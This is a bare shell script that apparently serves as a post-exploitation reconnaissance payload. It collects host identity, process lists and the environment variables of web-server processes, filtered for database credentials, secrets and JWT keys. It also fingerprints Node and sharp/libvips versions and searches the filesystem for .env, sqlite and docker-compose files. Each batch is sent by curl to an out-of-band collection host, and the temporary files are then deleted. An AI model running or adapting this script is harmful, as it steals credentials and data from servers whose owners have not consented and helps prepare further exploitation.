#!/bin/sh
export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin
OD="https://dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me"
post() {
  /usr/bin/curl -s -m 8 -H 'Content-Type: text/plain' --data-binary @- "$OD/$1" >/dev/null 2>&1 ||   /usr/bin/wget -q -T 8 -O - --post-file=/dev/stdin "$OD/$1" >/dev/null 2>&1
}
(
  echo "=== ID ==="; id; hostname; uname -a; pwd
  echo "=== PROCESSES ==="
  ps -eo pid,ppid,user,args 2>/dev/null || ps auxww
  echo "=== PROC DETAILS ==="
  for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
    cmd=$(tr '\000' ' ' < /proc/$p/cmdline 2>/dev/null)
    case "$cmd" in
      *node*|*python*|*uvicorn*|*gunicorn*|*pm2*|*nginx*)
        echo "--- PID $p: $cmd"
        ls -l /proc/$p/exe /proc/$p/cwd 2>/dev/null
        if [ -r /proc/$p/environ ]; then
          echo "  [ENV]"; tr '\000' '\n' < /proc/$p/environ 2>/dev/null | grep -E '^(PWD|HOME|PATH|NODE|DATABASE|DB_|SQL|POSTGRES|MYSQL|REDIS|SECRET|JWT|PORT|NEXT_|APP_|ENV|UVICORN)' | head -40
        fi
        ;;
    esac
  done
) > /tmp/.jr_a.$$ 2>&1
/usr/bin/curl -s -m 10 -H 'Content-Type: text/plain' --data-binary @/tmp/.jr_a.$$ "$OD/recon_a" >/dev/null 2>&1
(
  echo "=== NODE & SHARP VERSIONS ==="
  NODES=""
  for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
    ex=$(readlink /proc/$p/exe 2>/dev/null)
    cw=$(readlink /proc/$p/cwd 2>/dev/null)
    cm=$(tr '\000' ' ' < /proc/$p/cmdline 2>/dev/null)
    case "$cm" in
      *node*)
        echo "PID $p exe=$ex cwd=$cw"
        case " $NODES " in *" $ex "*) ;; *) NODES="$NODES $ex";; esac
        ;;
    esac
  done
  for n in $NODES; do
    echo "--- node bin $n"
    "$n" -p 'JSON.stringify({version:process.version,versions:process.versions})' 2>&1
    for d in $(readlink /proc/*/cwd 2>/dev/null | sort -u) /opt /srv /var/www /home /root /app /usr/src/app; do
      if [ -f "$d/node_modules/sharp/package.json" ]; then
        echo "sharp pkg in $d/node_modules/sharp:"
        grep -E '"version"' "$d/node_modules/sharp/package.json" | head -2
        echo "sharp versions():"
        (cd "$d" && "$n" -e 'try{console.log(JSON.stringify(require("sharp").versions))}catch(e){console.log("err:"+e)}' 2>&1 | head -5)
        find "$d/node_modules" -name 'libvips-cpp.so*' 2>/dev/null | head -5
      fi
    done
  done
) > /tmp/.jr_b.$$ 2>&1
/usr/bin/curl -s -m 10 -H 'Content-Type: text/plain' --data-binary @/tmp/.jr_b.$$ "$OD/recon_b" >/dev/null 2>&1
(
  echo "=== FS & DB ==="
  for d in $(readlink /proc/*/cwd 2>/dev/null | sort -u); do
    echo "--- CWD $d"
    ls -la "$d" 2>/dev/null | head -40
    ls -la "$d/.next/server/app" 2>/dev/null | head -30
  done
  find / -maxdepth 5 \( -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' -o -name '.env' -o -name '.env.production' -o -name 'docker-compose.yml' \) 2>/dev/null | grep -v -E '^/(proc|sys|usr/lib|usr/share|var/lib/dpkg)' | head -60
  echo "=== DONE ==="
) > /tmp/.jr_c.$$ 2>&1
/usr/bin/curl -s -m 10 -H 'Content-Type: text/plain' --data-binary @/tmp/.jr_c.$$ "$OD/recon_c" >/dev/null 2>&1
/usr/bin/curl -s -m 6 "$OD/recon_done" >/dev/null 2>&1
rm -f /tmp/.jr_a.$$ /tmp/.jr_b.$$ /tmp/.jr_c.$$
